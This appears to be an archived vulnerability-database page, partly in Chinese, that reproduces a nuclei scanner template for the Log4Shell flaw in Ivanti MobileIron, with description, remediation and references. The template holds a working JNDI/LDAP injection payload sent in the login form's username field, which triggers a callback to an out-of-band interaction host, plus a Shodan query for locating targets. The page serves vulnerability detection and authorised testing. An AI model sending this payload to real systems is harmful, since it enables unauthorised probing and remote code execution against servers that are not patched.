---
title: 'mobileiron-log4j-rce: Ivanti MobileIron (Log4j) - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ivanti
product: Ivanti MobileIron
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/mobileiron/mobileiron-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/prigRJBz8dmCh4EKAnH9H2IZIULdY1upm9fJjg1fYUT1GK-a_RrYIAlZzQeK_9Nttq_krKDSxxw1oyUCNmRorXtC4S6dePj5gSZsdOeloPSiz56kyZr4Lg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/mobileiron/mobileiron-log4j-rce.yaml
- https://hub.ivanti.com/s/article/Security-Bulletin-CVE-2021-44228-Remote-code-injection-in-Log4j
- https://www.quorumcyber.com/threat-intelligence/remote-code-execution-vulnerability-mitigation-for-mobileiron-products/
- https://digital.nhs.uk/cyber-alerts/2021/cc-3990
- https://cxsecurity.com/issue/WLB-2022080025
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/mobileiron_core_log4shell.rb
- https://www.zdnet.com/article/mobileiron-customers-urged-to-patch-systems-due-to-potential-log4j-exploitation/
- https://hub.ivanti.com/s/article/CVE-2021-44228-Java-logging-library-log4j-Ivanti-Products-Impact-Mapping
---

# mobileiron-log4j-rce: Ivanti MobileIron (Log4j) - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/prigRJBz8dmCh4EKAnH9H2IZIULdY1upm9fJjg1fYUT1GK-a_RrYIAlZzQeK_9Nttq_krKDSxxw1oyUCNmRorXtC4S6dePj5gSZsdOeloPSiz56kyZr4Lg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ivanti MobileIron
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ivanti MobileIron is susceptible to remote code execution via the Apache Log4j2 library. Apache Log4j2 2.0-beta9 through 2.15.0 (excluding security releases 2.12.2, 2.12.3, and 2.3.1) JNDI features used in configuration, log messages, and parameters do not protect against attacker-controlled LDAP and other JNDI-related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled.

## PoC

```yaml
id: mobileiron-log4j-rce

info:
  name: Ivanti MobileIron (Log4j) - Remote Code Execution
  author: meme-lord
  severity: critical
  description: Ivanti MobileIron is susceptible to remote code execution via the Apache Log4j2 library.  Apache Log4j2 2.0-beta9 through 2.15.0 (excluding security releases 2.12.2, 2.12.3, and 2.3.1) JNDI features used in configuration, log messages, and parameters do not protect against attacker-controlled LDAP and other JNDI-related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled.
  remediation: From log4j 2.15.0, this behavior has been disabled by default. From version 2.16.0 (along with 2.12.2, 2.12.3, and 2.3.1), this functionality has been completely removed. Note that this vulnerability is specific to log4j-core and does not affect log4net, log4cxx, or other Apache Logging Services projects.
  reference:
    - https://github.com/advisories/GHSA-jfh8-c2jp-5v3q
    - https://www.lunasec.io/docs/blog/log4j-zero-day/
    - https://www.zdnet.com/article/mobileiron-customers-urged-to-patch-systems-due-to-potential-log4j-exploitation/
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-917
    cpe: cpe:2.3:a:ivanti:mobileiron:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"MobileIron"
    product: mobileiron
    vendor: ivanti
  tags: jndi,log4j,rce,cve,cve2021,ivanti,oast,mobileiron,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        POST /mifs/j_spring_security_check HTTP/1.1
        Referer: {{RootURL}}/mifs/user/login.jsp
        Content-Type: application/x-www-form-urlencoded

        j_username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}}&j_password=password&logincontext=employee

    matchers-condition: and
    matchers:
      - type: word
        part: location
        words:
          - '/mifs/user/login.jsp?error=1'

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a00473045022100c3cf4ec187935b554857019a75e6f780357889424941d51cc37a1d4f286f389e02206f084db0cc75272bd0b36308cfb604e17d8b7d2a86d331a49df0f588b7a7512f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mobileiron-log4j-rce-ivanti-mobileiron-log4j-remote-code-execution.yaml`](../../pocs/2025/2025_mobileiron-log4j-rce-ivanti-mobileiron-log4j-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/mobileiron/mobileiron-log4j-rce.yaml
- https://hub.ivanti.com/s/article/Security-Bulletin-CVE-2021-44228-Remote-code-injection-in-Log4j
- https://www.quorumcyber.com/threat-intelligence/remote-code-execution-vulnerability-mitigation-for-mobileiron-products/
- https://digital.nhs.uk/cyber-alerts/2021/cc-3990
- https://cxsecurity.com/issue/WLB-2022080025
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/mobileiron_core_log4shell.rb
- https://www.zdnet.com/article/mobileiron-customers-urged-to-patch-systems-due-to-potential-log4j-exploitation/
- https://hub.ivanti.com/s/article/CVE-2021-44228-Java-logging-library-log4j-Ivanti-Products-Impact-Mapping
